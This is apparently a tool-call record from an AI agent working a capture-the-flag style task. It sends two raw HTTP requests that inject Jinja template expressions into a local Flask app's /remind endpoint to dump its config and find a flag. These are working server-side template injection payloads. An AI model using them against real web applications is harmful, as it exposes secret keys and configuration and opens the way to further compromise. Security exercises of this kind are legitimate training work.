# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"ssti_config_items","params":{"packet":"GET /remind?date=%7B%7Bconfig.items%28%29%7D%7D HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nCookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_6aV7w87xDB8.axUajA.VLaxIdXSPt-XkjVn2h3xvzy2OIo\r\nConnection: close\r\n\r\n","redirect-times":0,"save-packet":true,"timeout":10},"reason":"SSTI 读取 Flask 配置项，查找 flag","tool_name":"do_http_request"},{"identifier":"ssti_config_repr","params":{"packet":"GET /remind?date=%7B%7Bconfig%7D%7D HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nCookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_6aV7w87xDB8.axUajA.VLaxIdXSPt-XkjVn2h3xvzy2OIo\r\nConnection: close\r\n\r\n","redirect-times":0,"save-packet":true,"timeout":10},"reason":"SSTI 渲染 config 对象 repr，查找 flag","tool_name":"do_http_request"}],"identifier":"ssti_read_config"}
```

